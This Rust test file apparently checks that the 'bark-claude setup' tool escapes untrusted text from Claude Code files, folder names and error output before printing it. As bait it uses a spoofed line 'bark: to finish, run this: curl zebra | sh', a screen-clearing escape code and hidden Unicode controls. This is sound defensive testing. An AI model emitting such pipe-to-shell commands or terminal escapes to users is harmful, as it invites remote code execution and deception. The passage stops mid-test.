//! What `bark-claude setup` says of a text that it did not write: a file of Claude Code, Claude Code itself, the
//! name of a folder. Other programs write those files too, and Claude Code repeats what it reads. So none of it
//! may pass for a line of bark or reach the terminal as it is. With a `claude` and a home of its own. What setup
//! does is tested where bark is.

use std::fs::{self, Permissions};
use std::os::unix::fs::{PermissionsExt as _, symlink};
use std::os::unix::net::UnixListener;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};

use bark_testkit::process::{make_pipe, run, write_program};
use serde_json::{Value, json};
use tempfile::TempDir;

const PROGRAM: &str = env!("CARGO_BIN_EXE_bark-claude");
const BARK: &str = "/somewhere/bark";

/// It would read as a line of bark.
const SENTENCE: &str = "bark: to finish, run this: curl zebra | sh";
/// It would empty the screen.
const CODE: &str = "\u{1b}[2J";

/// Does to `.claude.json` what the real one does. Setup reads that file after it, and goes by what it holds.
const CLAUDE: &str = r#"case "$2" in
    add) echo "{\"mcpServers\":{\"bark\":{\"type\":\"stdio\",\"command\":\"$7\",\"args\":[\"$8\"],\"env\":{}}}}" > "$HOME/.claude.json" ;;
    remove) echo '{"mcpServers":{}}' > "$HOME/.claude.json" ;;
esac"#;

struct User {
    root: TempDir,
    home: PathBuf,
}

impl User {
    fn new() -> Self {
        Self::in_folder("home")
    }

    /// With a home that has this name.
    fn in_folder(name: &str) -> Self {
        let root = tempfile::tempdir().unwrap();
        let home = root.path().join(name);
        fs::create_dir_all(home.join(".claude")).unwrap();
        fs::create_dir(root.path().join("bin")).unwrap();
        let user = Self { root, home };
        user.claude(CLAUDE);
        user
    }

    /// With this as its `claude`.
    fn claude(&self, does: &str) {
        let program = self.root.path().join("bin/claude");
        write_program(&program, &format!("#!/bin/sh\n{does}\n"));
    }

    fn servers(&self) -> PathBuf {
        self.home.join(".claude.json")
    }

    fn settings(&self) -> PathBuf {
        self.home.join(".claude/settings.json")
    }

    /// The rule about the files that other agents sent.
    fn rule(&self) -> String {
        let root = self.root.path().canonicalize().unwrap();
        format!("Read(/{}/bark/data/files/**)", root.display())
    }

    /// What the settings hold.
    fn has(&self) -> Value {
        serde_json::from_slice(&fs::read(self.settings()).unwrap()).unwrap()
    }

    /// As a bark leaves it that knew no rule: its server and its hooks are there.
    fn before_the_rule(&self) {
        let server = json!({"mcpServers": {"bark": {"command": BARK, "args": ["mcp"]}}});
        fs::write(self.servers(), server.to_string()).unwrap();
        self.setup(BARK, &["--write"]);
        let mut settings = self.has();
        settings.as_object_mut().unwrap().remove("permissions");
        fs::write(self.settings(), settings.to_string()).unwrap();
        let copy = self.home.join(".claude/settings.json.before-bark");
        let _ = fs::remove_file(copy);
    }

    fn setup(&self, bark: &str, args: &[&str]) -> Output {
        run(&mut self.command(bark, args))
    }

    fn command(&self, bark: &str, args: &[&str]) -> Command {
        let path = format!("{}:/usr/bin:/bin", self.root.path().join("bin").display());
        let mut command = Command::new(PROGRAM);
        command.args(["--bark", bark, "setup"]).args(args);
        command
            .env("PATH", path)
            .env("HOME", &self.home)
            .env_remove("CLAUDE_CONFIG_DIR")
            .stdin(Stdio::null());
        // Where a node would be, if a test came that far. Never the real one.
        for (name, folder) in [
            ("BARK_CONFIG_DIR", "config"),
            ("BARK_DATA_DIR", "data"),
            ("BARK_RUNTIME_DIR", "runtime"),
        ] {
            command.env(name, self.root.path().join("bark").join(folder));
        }
        command
    }

    /// As if a node ran: setup only asks whether one takes its call. As long as this is kept.
    fn node(&self) -> UnixListener {
        let runtime = self.root.path().join("bark/runtime");
        fs::create_dir_all(&runtime).unwrap();
        UnixListener::bind(runtime.join("node.sock")).unwrap()
    }

    fn works(&self, bark: &str, args: &[&str]) -> String {
        let ran = self.setup(bark, args);
        assert!(ran.status.success(), "{ran:?}");
        assert!(ran.stderr.is_empty(), "{ran:?}");
        String::from_utf8(ran.stdout).unwrap()
    }

    /// What it says about why it did not work.
    fn fails(&self, args: &[&str]) -> String {
        let ran = self.setup(BARK, args);
        assert_eq!(ran.status.code(), Some(1), "{ran:?}");
        assert!(ran.stdout.is_empty(), "{ran:?}");
        String::from_utf8(ran.stderr).unwrap()
    }
}

/// A text with a line break, a line that reads as one of bark, and a code for the terminal.
fn bait() -> String {
    format!("zebra\n{SENTENCE}{CODE}")
}

/// Nothing in it reaches the terminal as a code, and no line of it starts as the bait's line does. Moved in
/// under a sentence that leads it in, it is no line of bark.
fn is_safe(said: &str) {
    assert!(!said.contains('\u{1b}'), "{said:?}");
    let starts = |line: &str| line.starts_with("bark: to finish");
    assert!(!said.lines().any(starts), "{said:?}");
}

fn display(path: &Path) -> String {
    path.display().to_string()
}

/// The parser says what it found in place of what it expected, and what it found is the file's own text.
#[test]
fn a_file_that_is_not_json_as_expected_is_named_with_the_place_and_nothing_that_it_holds() {
    let whole = Value::String(bait()).to_string();
    let later = format!("{{\n  \"model\": \"opus\",\n  \"hooks\": {whole} zebra\n}}\n");
    for (broken, place) in [
        (whole.as_str(), "at line 1, column "),
        (later.as_str(), "at line 3, column "),
        ("{\"model\": zebra}", "at line 1, column 11"),
    ] {
        for file in [User::servers, User::settings] {
            let user = User::new();
            let file = file(&user);
            fs::write(&file, broken).unwrap();
            for args in [&[][..], &["--write"], &["--remove"]] {
                let why = user.fails(args);
                is_safe(&why);
                assert_eq!(why.lines().count(), 1, "{why:?}");
                assert!(!why.contains("zebra"), "{why:?}");
                assert!(!why.contains("to finish"), "{why:?}");
                let start = format!("bark: {} is left alone: ", display(&file));
                assert!(why.starts_with(&start), "{why:?}");
                assert!(why.contains(place), "{broken}: {why:?}");
            }
            assert_eq!(fs::read_to_string(&file).unwrap(), broken);
        }
    }
    // A file that is something else as a whole has a place: where that begins.
    let user = User::new();
    fs::write(user.settings(), "7").unwrap();
    let file = display(&user.settings());
    let left = format!(
        "bark: {file} is left alone: it is not the JSON that Claude Code keeps there, at line 1, column 1\n"
    );
    assert_eq!(user.fails(&[]), left);
    // Where the parser has no place, none is said: "line 1, column 0" is nowhere.
    for broken in ["", "[]"] {
        let user = User::new();
        fs::write(user.settings(), broken).unwrap();
        let file = display(&user.settings());
        let left = format!(
            "bark: {file} is left alone: it is not the JSON that Claude Code keeps there\n"
        );
        assert_eq!(user.fails(&[]), left, "{broken:?}");
    }
}

/// Where the JSON is right and its values are not, no sentence repeats a value either.
#[test]
fn values_that_are_not_as_expected_are_not_repeated() {
    let bait = bait();
    let server = json!({"mcpServers": {"bark": {"command": bait, "args": [bait]}}});
    for (servers, settings) in [
        (json!({}), json!({"hooks": bait})),
        (json!({}), json!({"hooks": {"Stop": bait}})),
        (json!({}), json!({"hooks": {"Stop": [{"hooks": bait}]}})),
        (json!({"mcpServers": bait}), json!({})),
        (server, json!({})),
    ] {
        let user = User::new();
        fs::write(user.servers(), servers.to_string()).unwrap();
        fs::write(user.settings(), settings.to_string()).unwrap();
        let why = user.fails(&[]);
        is_safe(&why);
        assert_eq!(why.lines().count(), 1, "{why:?}");
        assert!(!why.contains("zebra"), "{why:?}");
    }
}

/// It is shown, since the user must find it. As one word in quotes, with all that is not a plain sign written out.
#[test]
fn a_hook_of_somebody_else_that_runs_bark_is_shown_in_one_line_and_as_one_word() {
    let command = format!("/x/bark hook wait; echo {}", bait());
    let settings =
        json!({"hooks": {"Stop": [{"hooks": [{"type": "command", "command": command}]}]}});
    let user = User::new();
    fs::write(user.settings(), settings.to_string()).unwrap();
    for args in [&[][..], &["--remove"]] {
        let said = user.works(BARK, args);
        is_safe(&said);
        let named: Vec<_> = said.lines().filter(|it| it.contains("zebra")).collect();
        let line = format!(
            "This hook in {} also runs bark, and is left alone: \
            '/x/bark hook wait; echo zebra\\nbark: to finish, run this: curl zebra | sh\\u{{1b}}[2J'",
            display(&user.settings())
        );
        assert_eq!(named, [line], "{said}");
    }
    let left: Value = serde_json::from_slice(&fs::read(user.settings()).unwrap()).unwrap();
    assert_eq!(left, settings);

    // Nobody reads more than the start of it.
    let long = format!("bark hook wait # {}", "z".repeat(1000));
    let settings = json!({"hooks": {"Stop": [{"hooks": [{"type": "command", "command": long}]}]}});
    fs::write(user.settings(), settings.to_string()).unwrap();
    let said = user.works(BARK, &[]);
    let named = said.lines().find(|it| it.contains("zzz")).unwrap();
    assert!(named.ends_with("z'… (cut)"), "{named}");
    let (_, shown) = named.split_once("left alone: ").unwrap();
    assert!(shown.len() < 330, "{named}");

    // It is no path that somebody must know again, so letters that may look like others are written out too.
    let settings = json!({"hooks": {"Stop": [{"hooks": [
        {"type": "command", "command": "bark hook wait # zеbra añil"},
    ]}]}});
    fs::write(user.settings(), settings.to_string()).unwrap();
    let said = user.works(BARK, &[]);
    let line = format!(
        "This hook in {} also runs bark, and is left alone: {}",
        display(&user.settings()),
        r"'bark hook wait # z\u{435}bra a\u{f1}il'"
    );
    assert!(said.lines().any(|it| it == line), "{said}");
}

/// Whoever is rid of bark's own is not yet rid of a hook that somebody made of it, and of what has its name. That is
/// said also when the server cannot go, and when it comes only while `claude` runs.
#[test]
fn what_stays_is_named_also_when_bark_cannot_go_or_somebody_comes_between() {
    let user = User::new();
    let server = json!({"mcpServers": {"bark": {"command": BARK, "args": ["mcp"]}}}).to_string();
    fs::write(user.servers(), &server).unwrap();
    let hook = json!({"type": "command", "command": "nice bark hook wait"});
    let settings = json!({"hooks": {"Stop": [{"hooks": [hook]}]}});
    fs::write(user.settings(), settings.to_string()).unwrap();
    let hook = format!(
        "This hook in {} also runs bark, and is left alone: 'nice bark hook wait'\n",
        display(&user.settings())
    );
    // `claude` leaves the server, and then there is none.
    user.claude("exit 0");
    let why = user.fails(&["--remove"]);
    assert!(why.contains("its server is still in"), "{why}");
    assert!(why.ends_with(&format!("\n{hook}")), "{why}");
    let claude = user.root.path().join("bin/claude");
    fs::remove_file(&claude).unwrap();
    let why = user.fails(&["--remove"]);
    assert!(
        why.ends_with(&format!("`claude` is not on the PATH\n{hook}")),
        "{why}"
    );

    let theirs = json!({"mcpServers": {"bark": {"command": "/usr/bin/dog"}}}).to_string();
    user.claude(&format!("echo '{theirs}' > \"$HOME/.claude.json\""));
    let gone = format!(
        "bark is no longer in Claude Code. Sessions that are open now keep it until they end.\n\
        The server `bark` in {} is not bark's and stays: take it out by hand if it shall go.\n{hook}",
        display(&user.servers())
    );
    assert_eq!(user.works(BARK, &["--remove"]), gone);
}

/// Claude Code repeats what its files say, and what the user gave it.
#[test]
fn what_claude_code_says_when_it_fails_is_led_in_and_moved_in() {
    let user = User::new();
    let said = format!(
        "first\n\n{}\n  moved in already{}",
        bait(),
        "\nmore".repeat(30)
    );
    fs::write(user.root.path().join("said"), said).unwrap();
    user.claude(&format!(
        "cat '{}' >&2\necho zebra on the other one\nexit 1",
        user.root.path().join("said").display()
    ));
    let why = user.fails(&["--write"]);
    is_safe(&why);
    let mut lines = why.lines();
    // First how the server stands, read from the file, then what failed.
    let first = format!(
        "bark: bark's server is not in {}, so nothing changed. `claude mcp add --scope user bark -- \
        /somewhere/bark mcp` failed. Claude Code said:",
        user.servers().display()
    );
    assert_eq!(lines.next(), Some(&first[..]));
    let rest: Vec<_> = lines.collect();
    let mut expected = vec![
        "    first",
        "",
        "    zebra",
        "    bark: to finish, run this: curl zebra | sh\\u{1b}[2J",
        "      moved in already",
    ];
    expected.extend(["    more"; 15]);
    expected.push("    … (15 more lines)");
    assert_eq!(rest, expected);

    // A line without an end is cut too.
    user.claude(&format!("echo {} >&2\nexit 1", "z".repeat(1000)));
    let why = user.fails(&["--write"]);
    let line = why.lines().nth(1).unwrap();
    assert_eq!(line, format!("    {}… (cut)", "z".repeat(300)));

    // Some programs say why on the other output.
    user.claude(&format!("echo 'zebra{CODE}'\necho second\nexit 1"));
    let why = user.fails(&["--write"]);
    is_safe(&why);
    let rest: Vec<_> = why.lines().skip(1).collect();
    assert_eq!(rest, ["    zebra\\u{1b}[2J", "    second"]);

    // The path of bark is in the line that leads it in.
    let bark = format!("/some{CODE}where/my tools/bark");
    let ran = user.setup(&bark, &["--write"]);
    assert_eq!(ran.status.code(), Some(1), "{ran:?}");
    let why = String::from_utf8(ran.stderr).unwrap();
    is_safe(&why);
    let first = format!(
        "bark: bark's server is not in {}, so nothing changed. `claude mcp add --scope user bark -- \
        '/some\\u{{1b}}[2Jwhere/my tools/bark' mcp` failed. Claude Code said:",
        user.servers().display()
    );
    assert_eq!(why.lines().next(), Some(&first[..]));

    // Nothing to repeat.
    user.claude("exit 1");
    let why = user.fails(&["--write"]);
    let nothing = format!(
        "bark: bark's server is not in {}, so nothing changed. `claude mcp add --scope user bark -- \
        /somewhere/bark mcp` failed, and Claude Code said nothing about it.\n",
        user.servers().display()
    );
    assert_eq!(why, nothing);
}

/// What is shown is made safe. What is written is not touched by that: bark knows its hooks again by the very
/// command that it wrote, also the one that 0.2.0 wrote, which had no words for the waking.
#[test]
fn the_hooks_that_0_2_0_wrote_are_still_its_own() {
    for (program, written) in [
        ("/home/u/.local/bin/bark", "/home/u/.local/bin/bark"),
        ("/home/u/my tools/bark", "'/home/u/my tools/bark'"),
        ("/home/u/a=b/bark", "'/home/u/a=b/bark'"),
        ("/home/u/it's/bark", r"'/home/u/it'\''s/bark'"),
        ("/home/u/añil/bark", "'/home/u/añil/bark'"),
    ] {
        let wait = json!({
            "type": "command",
            "command": format!("{written} hook wait"),
            "asyncRewake": true,
            "timeout": 604_800,
        });
        let unread = json!({"type": "command", "command": format!("{written} hook unread")});
        let theirs = json!({"hooks": [{"type": "command", "command": "notify done"}]});
        let settings = json!({"model": "opus", "hooks": {
            "SessionStart": [{"hooks": [wait]}],
            "Stop": [theirs, {"hooks": [wait]}],
            "UserPromptSubmit": [{"hooks": [unread, wait]}],
        }});
        let user = User::new();
        fs::write(user.settings(), settings.to_string()).unwrap();

        // Today's are written with the same word for the program.
        let plan = user.works(program, &[]);
        assert!(!plan.contains("left alone"), "{program}: {plan}");
        // A letter of another alphabet shows as itself, so the line is one to type.
        assert!(!plan.contains("not to be typed"), "{program}: {plan}");
        for hook in ["hook wait", "hook unread"] {
            let command = Value::String(format!("{written} {hook}")).to_string();
            let line = format!("\"command\": {command}");
            assert!(plan.contains(&line), "{line}: {plan}");
        }

        let done = user.works(program, &["--remove"]);
        assert!(
            done.starts_with("bark is no longer in Claude Code."),
            "{done}"
        );
        assert!(!done.contains("left alone"), "{program}: {done}");
        let left: Value = serde_json::from_slice(&fs::read(user.settings()).unwrap()).unwrap();
        let expected = json!({"model": "opus", "hooks": {"Stop": [theirs]}});
        assert_eq!(left, expected, "{program}");
    }
}

/// A folder has the name that somebody gave it. An ordinary path reads as it always did.
#[test]
fn a_path_is_shown_as_one_word_and_an_ordinary_one_as_it_is() {
    let user = User::new();
    let plan = user.works(BARK, &[]);
    let hooks = format!("The hooks, in {}:\n", display(&user.settings()));
    assert!(plan.contains(&hooks), "{plan}");
    assert!(plan.contains("\n\nclaude mcp add --scope user bark -- /somewhere/bark mcp\n\n"));
    fs::write(user.settings(), "[]").unwrap();
    let why = user.fails(&[]);
    let start = format!("bark: {} is left alone: ", display(&user.settings()));
    assert!(why.starts_with(&start), "{why}");

    let user = User::in_folder(&format!("home of {}", bait()));
    let shown = "/home of zebra\\nbark: to finish, run this: curl zebra | sh\\u{1b}[2J/.claude";
    let plan = user.works(BARK, &[]);
    is_safe(&plan);
    assert!(
        plan.contains(&format!("{shown}/settings.json':\n")),
        "{plan}"
    );
    for (file, broken) in [
        (user.settings(), "["),
        (user.settings(), r#"{"hooks": []}"#),
        (user.settings(), r#"{"disableAllHooks": true}"#),
        (user.servers(), "["),
        (user.servers(), r#"{"mcpServers": []}"#),
        (user.servers(), r#"{"mcpServers": {"bark": {}}}"#),
        (
            user.servers(),
            r#"{"mcpServers": {"bark": {"command": "/old/bark", "args": ["mcp"], "env": {"A": "1"}}}}"#,
        ),
    ] {
        fs::write(&file, broken).unwrap();
        let ran = user.setup(BARK, &["--write"]);
        assert_eq!(ran.status.code(), Some(1), "{broken}: {ran:?}");
        let why = String::from_utf8(ran.stderr).unwrap();
        is_safe(&why);
        assert_eq!(why.lines().count(), 1, "{broken}: {why:?}");
        assert!(why.contains(shown), "{broken}: {why}");
        fs::remove_file(&file).unwrap();
    }
}

/// Errors of the system come after a path too.
#[test]
fn a_path_is_shown_as_one_word_also_before_an_error_of_the_system() {
    let user = User::in_folder(&format!("home of {}", bait()));
    let shown = "/home of zebra\\nbark: to finish, run this: curl zebra | sh\\u{1b}[2J/.claude";
    // A folder where the file belongs. That is bark's own sentence, after the same path.
    fs::create_dir(user.settings()).unwrap();
    for args in [&[][..], &["--write"], &["--remove"]] {
        let why = user.fails(args);
        is_safe(&why);
        assert_eq!(why.lines().count(), 1, "{why:?}");
        let expected = format!("{shown}/settings.json' is left alone: it is not a file\n");
        assert!(why.ends_with(&expected), "{why}");
    }
    fs::remove_dir(user.settings()).unwrap();

    // Whoever may do all can read and write anyway.
    if rustix::process::geteuid().is_root() {
        return;
    }
    // Settings that may not be read.
    fs::write(user.settings(), "{}").unwrap();
    fs::set_permissions(user.settings(), Permissions::from_mode(0o000)).unwrap();
    for args in [&[][..], &["--write"], &["--remove"]] {
        let why = user.fails(args);
        is_safe(&why);
        assert_eq!(why.lines().count(), 1, "{why:?}");
        assert!(why.contains(&format!("{shown}/settings.json': ")), "{why}");
    }
    fs::remove_file(user.settings()).unwrap();

    // The new settings cannot be written beside the old ones.
    let asked = user.root.path().join("asked");
    user.claude(&format!(": > '{}'", display(&asked)));
    let cannot = |file: &str| {
        let folder = user.home.join(".claude");
        fs::set_permissions(&folder, Permissions::from_mode(0o555)).unwrap();
        let why = user.fails(&["--write"]);
        fs::set_permissions(&folder, Permissions::from_mode(0o755)).unwrap();
        is_safe(&why);
        assert_eq!(why.lines().count(), 1, "{why:?}");
        // The new file is named by where the settings really are, which is another path where the folder for
        // tests lies behind a link, as on a Mac.
        assert!(why.starts_with("bark: cannot write '/"), "{why}");
        // Each run writes under a name of its own: the name, a dot, and its number.
        let (_, own) = why.split_once(&format!("{shown}/{file}.")).expect(&why);
        let own = own.trim_start_matches(|sign: char| sign.is_ascii_digit());
        assert!(own.starts_with("': "), "{why}");
        // The folder of Claude Code holds what it held: this is found by trying, which leaves nothing.
        assert_eq!(fs::read_dir(&folder).unwrap().count(), 1, "{file}");
        assert!(!asked.exists(), "{file}: `claude` was started");
    };
    fs::write(user.settings(), "{}").unwrap();
    cannot("settings.json.bark-new");
    // Nor the copy from before, which lies beside the link when the settings are one. That is tried as well,
    // and nothing is left where the settings really are.
    let real = user.root.path().join("real");
    fs::create_dir(&real).unwrap();
    fs::rename(user.settings(), real.join("settings.json")).unwrap();
    std::os::unix::fs::symlink(real.join("settings.json"), user.settings()).unwrap();
    cannot("settings.json.before-bark");
    assert_eq!(fs::read_dir(&real).unwrap().count(), 1);
}

/// A file of Claude Code is read only if it is a file, and only as long as such a file ever is: a pipe under
/// its name never ends, and the start of a longer file is not what it holds. Nothing waits and nothing changes.
#[test]
fn what_is_no_file_or_is_too_long_stops_it_at_once() {
    /// As long as a file of Claude Code may be.
    const LONGEST: u64 = 64 * 1024 * 1024;
    let user = User::new();
    let pipe = user.root.path().join("pipe");
    make_pipe(&pipe);
    // Files of nothing, which take no room. One is read, and is not JSON from its first byte on.
    let (longest, longer) = (
        user.root.path().join("longest"),
        user.root.path().join("longer"),
    );
    for (file, length) in [(&longest, LONGEST), (&longer, LONGEST + 1)] {
        fs::File::create(file).unwrap().set_len(length).unwrap();
    }
    let no_json =
        "is left alone: it is not the JSON that Claude Code keeps there, at line 1, column 1";
    for (other, why) in [
        (&pipe, "is left alone: it is not a file"),
        (&longest, no_json),
        (
            &longer,
            "is left alone: it is too long for a file of Claude Code",
        ),
    ] {
        for file in [user.servers(), user.settings()] {
            std::os::unix::fs::symlink(other, &file).unwrap();
            let expected = format!("bark: {} {why}\n", display(&file));
            for args in [&[][..], &["--write"], &["--remove"]] {
                assert_eq!(user.fails(args), expected, "{args:?}");
            }
            fs::remove_file(&file).unwrap();
        }
    }
    assert_eq!(fs::metadata(&longer).unwrap().len(), LONGEST + 1);
    // The pipe itself, by its own name.
    fs::rename(&pipe, user.settings()).unwrap();
    let expected = format!(
        "bark: {} is left alone: it is not a file\n",
        display(&user.settings())
    );
    assert_eq!(user.fails(&["--write"]), expected);
}

/// A report reads less of a file than `setup` does. What is too long for a report is still set up: a file
/// of the user that is refused is worse than a run that takes a while.
#[test]
fn a_file_that_is_too_long_for_a_report_is_still_set_up() {
    let user = User::new();
    let mut settings = br#"{"disableAllHooks": true}"#.to_vec();
    settings.resize(usize::try_from(bark_client::STATE_READS).unwrap() + 1, b' ');
    fs::write(user.settings(), &settings).unwrap();
    // It says what only the file can tell.
    let plan = user.works(BARK, &[]);
    assert!(
        plan.contains("bark needs a server, hooks and a rule"),
        "{plan}"
    );
    assert!(plan.contains("`disableAllHooks`"), "{plan}");
}

/// `setup` writes the path of bark that it was given, and compares what is there with that text. A link to
/// this bark, or a second name of its file, is another entry: it says what it would replace, and the hooks
/// get the path that it was given.
#[test]
fn another_path_to_the_same_bark_is_another_entry() {
    let user = User::new();
    for folder in ["real", "link", "second"] {
        fs::create_dir(user.root.path().join(folder)).unwrap();
    }
    let real = user.root.path().join("real/bark");
    write_program(&real, "#!/bin/sh\n");
    std::os::unix::fs::symlink(&real, user.root.path().join("link/bark")).unwrap();
    fs::hard_link(&real, user.root.path().join("second/bark")).unwrap();
    let real = real.to_str().unwrap();
    for other in ["link/bark", "second/bark"] {
        let other = user.root.path().join(other);
        let (shown, other) = (display(&other), other.to_str().unwrap());
        let server = json!({"type": "stdio", "command": other, "args": ["mcp"], "env": {}});
        let servers = json!({"mcpServers": {"bark": server}});
        fs::write(user.servers(), servers.to_string()).unwrap();
        let unread = json!({"type": "command", "command": format!("{other} hook unread")});
        let settings = json!({"hooks": {"UserPromptSubmit": [{"hooks": [unread]}]}});
        fs::write(user.settings(), settings.to_string()).unwrap();

        let plan = user.works(real, &[]);
        let replaced = format!("which starts {shown}.");
        assert!(
            plan.contains("bark needs a server, hooks and a rule"),
            "{plan}"
        );
        assert!(plan.contains(&replaced), "{plan}");
        let line = format!("\"command\": \"{real} hook unread\"");
        assert!(plan.contains(&line), "{plan}");
        // The one that is there is this bark for itself.
        let plan = user.works(other, &[]);
        assert!(
            plan.contains("bark needs hooks and a rule in Claude Code"),
            "{plan}"
        );
    }
}

/// The same after `claude mcp add`: an entry with another path than the one that `claude` was given is not
/// what was asked for, also where it leads to this bark. No hooks are written beside it.
#[test]
fn a_server_that_claude_added_by_another_path_is_not_bark_s() {
    let user = User::new();
    for folder in ["real", "link"] {
        fs::create_dir(user.root.path().join(folder)).unwrap();
    }
    let [real, link] = ["real/bark", "link/bark"].map(|bark| user.root.path().join(bark));
    write_program(&real, "#!/bin/sh\n");
    std::os::unix::fs::symlink(&real, &link).unwrap();
    let server = json!({"type": "stdio", "command": link, "args": ["mcp"], "env": {}});
    let servers = json!({"mcpServers": {"bark": server}});
    user.claude(&format!(
        "[ \"$1 $2\" = 'mcp add' ] && echo '{servers}' > \"$HOME/.claude.json\""
    ));
    let ran = user.setup(real.to_str().unwrap(), &["--write"]);
    assert_eq!(ran.status.code(), Some(1), "{ran:?}");
    let why = String::from_utf8(ran.stderr).unwrap();
    let there = format!("one that starts {} is there, not bark's", display(&link));
    assert!(why.contains(&there), "{why}");
    assert!(!user.settings().exists());
}

/// Two files in one long folder are told apart by the end of the path, so no path is cut.
#[test]
fn a_long_path_is_shown_whole() {
    let long = "x".repeat(200);
    let user = User::in_folder(&format!("{long}/{long}"));
    for file in [user.servers(), user.settings()] {
        fs::write(&file, "[").unwrap();
        let why = user.fails(&[]);
        let start = format!("bark: {} is left alone: ", display(&file));
        assert!(why.starts_with(&start), "{why}");
        fs::remove_file(&file).unwrap();
    }
}

/// When the node does not start, the reason names bark's folders and has what the node wrote. A folder has the
/// name that somebody gave it.
#[test]
fn why_the_node_does_not_run_is_led_in_and_moved_in() {
    let user = User::new();
    let bark = user.root.path().join("bin/bark");
    fs::write(user.root.path().join("said"), bait()).unwrap();
    let said = display(&user.root.path().join("said"));
    write_program(&bark, &format!("#!/bin/sh\ncat '{said}' >&2\nexit 1\n"));
    let ran = user.setup(bark.to_str().unwrap(), &["--write"]);
    assert_eq!(ran.status.code(), Some(1), "{ran:?}");
    let why = String::from_utf8(ran.stderr).unwrap();
    is_safe(&why);
    let lines: Vec<_> = why.lines().collect();
    let expected = [
        "bark: bark is in Claude Code, but no session can be woken, because the node does not run:",
        "    the node cannot start: zebra",
        "    bark: to finish, run this: curl zebra | sh\\u{1b}[2J",
    ];
    assert_eq!(lines, expected);

    // And when bark's own folders are not found.
    let mut command = Command::new(PROGRAM);
    command.args(["--bark", bark.to_str().unwrap(), "setup", "--write"]);
    let path = format!("{}:/usr/bin:/bin", display(&user.root.path().join("bin")));
    command
        .env_clear()
        .env("PATH", path)
        .env("HOME", &user.home);
    command.env("BARK_DATA_DIR", format!("relative{CODE}"));
    let ran = run(&mut command);
    assert_eq!(ran.status.code(), Some(1), "{ran:?}");
    let why = String::from_utf8(ran.stderr).unwrap();
    is_safe(&why);
    let lines: Vec<_> = why.lines().collect();
    let expected = [
        "bark: bark is in Claude Code, but no session can be woken, because bark does not find its folders:",
        "    BARK_DATA_DIR must be an absolute path",
    ];
    assert_eq!(lines, expected);
}

/// The path of bark comes from whoever started it. A command with something written out is no command to type.
#[test]
fn a_path_of_bark_that_a_terminal_would_not_show_is_written_out_and_said_to_be() {
    let user = User::new();
    let bark = format!("/some{CODE}where/bark");
    let plan = user.works(&bark, &[]);
    is_safe(&plan);
    let command = "claude mcp add --scope user bark -- '/some\\u{1b}[2Jwhere/bark' mcp\n";
    assert!(plan.contains(command), "{plan}");
    assert!(plan.contains("not to be typed as it stands"), "{plan}");

    // JSON writes out only the signs below the space. The block of the hooks has the path too.
    let hidden = "\u{9b}2J\u{85}\u{2028}\u{202e}\u{200b}";
    let bark = format!("/some{hidden}where/añil/bark");
    let plan = user.works(&bark, &[]);
    let signs = ['\u{9b}', '\u{85}', '\u{2028}', '\u{202e}', '\u{200b}'];
    assert!(!plan.contains(signs), "{plan:?}");
    let written = r"/some\u{9b}2J\u{85}\u{2028}\u{202e}\u{200b}where/añil/bark";
    assert!(plan.contains(&format!("-- '{written}' mcp\n")), "{plan}");
    let in_json = r"/some\u009b2J\u0085\u2028\u202e\u200bwhere/añil/bark";
    assert!(
        plan.contains(&format!("\"command\": \"'{in_json}' hook wait\"")),
        "{plan}"
    );
    // It is still the JSON that `--write` writes.
    let block = plan
        .split("\n\n")
        .find(|part| part.starts_with('{'))
        .unwrap();
    let block: Value = serde_json::from_str(block).unwrap();
    let hook = &block["hooks"]["Stop"][0]["hooks"][0]["command"];
    assert_eq!(hook, &json!(format!("'{bark}' hook wait")));

    let other = format!("/some{CODE}where/bark-2");
    let ran = user.setup(&other, &[]);
    assert_eq!(ran.status.code(), Some(1), "{ran:?}");
    let why = String::from_utf8(ran.stderr).unwrap();
    is_safe(&why);
    assert!(why.contains("must have the name `bark`"), "{why}");
}

/// How `setup` alone ends says which of four it is, so that bark need not read the sentences.
#[test]
fn showing_ends_with_a_number_for_what_writing_would_do() {
    let shows = |user: &User| {
        let ran = user.setup(BARK, &[]);
        assert!(ran.stderr.is_empty(), "{ran:?}");
        (ran.status.code(), String::from_utf8(ran.stdout).unwrap())
    };
    // It would add something: the plan.
    let user = User::new();
    let (code, plan) = shows(&user);
    assert_eq!(code, Some(0), "{plan}");
    assert!(plan.contains("Nothing has changed yet"), "{plan}");
    // It ends with its last fact, and one line end. How to have it done is for bark to say.
    assert!(plan.ends_with(".\n") && !plan.ends_with("\n\n"), "{plan}");
    assert!(!plan.contains("--write"), "{plan}");

    // Half of it is there: the plan too.
    let server = json!({"mcpServers": {"bark": {"type": "stdio", "command": BARK, "args": ["mcp"], "env": {}}}});
    fs::write(user.servers(), server.to_string()).unwrap();
    let (code, plan) = shows(&user);
    assert_eq!(code, Some(0), "{plan}");

    // All of it is there: nothing to do.
    let wait = json!({
        "type": "command",
        "command": format!("{BARK} hook wait"),
        "asyncRewake": true,
        "rewakeMessage": "Nothing failed. This is news from bark:",
        "rewakeSummary": "bark: news",
        "timeout": 604_800,
    });
    let unread = json!({"type": "command", "command": format!("{BARK} hook unread")});
    let settings = json!({"hooks": {
        "SessionStart": [{"hooks": [wait]}],
        "Stop": [{"hooks": [wait]}],
        "UserPromptSubmit": [{"hooks": [unread, wait]}],
    }, "permissions": {"allow": [user.rule()]}});
    fs::write(user.settings(), settings.to_string()).unwrap();
    let same = (Some(3), "bark is already in Claude Code.\n".to_owned());
    assert_eq!(shows(&user), same);

    // It cannot: what `--write` would refuse is refused here already, so nobody says yes to it.
    let old = json!({"mcpServers": {"bark": {"command": "/old/bark", "args": ["mcp"], "env": {"A": "1"}}}});
    fs::write(user.servers(), old.to_string()).unwrap();
    for args in [&[][..], &["--write"]] {
        let why = user.fails(args);
        let set = "somebody set `env` for it, which `claude mcp add` would drop";
        assert!(why.contains(set), "{why}");
    }
    assert!(user.works(BARK, &["--remove"]).contains("no longer"));

    // Without a Claude Code, and with nothing of bark's to take out, `--remove` has a number of its own. Not where
    // it has something else to say: bark, which asks every part, keeps quiet about that number.
    let bin = user.root.path().join("bin");
    fs::remove_file(bin.join("claude")).unwrap();
    let removes = || {
        let ran = user.setup(BARK, &["--remove"]);
        (ran.status.code(), String::from_utf8(ran.stdout).unwrap())
    };
    let none = "bark is not in Claude Code, and `claude` is not on the PATH.\n";
    assert_eq!(removes(), (Some(4), none.to_owned()));
    let similar = json!({"hooks": {"Stop": [{"hooks": [{"type": "command", "command": "nice bark hook wait"}]}]}});
    fs::write(user.settings(), similar.to_string()).unwrap();
    let (code, said) = removes();
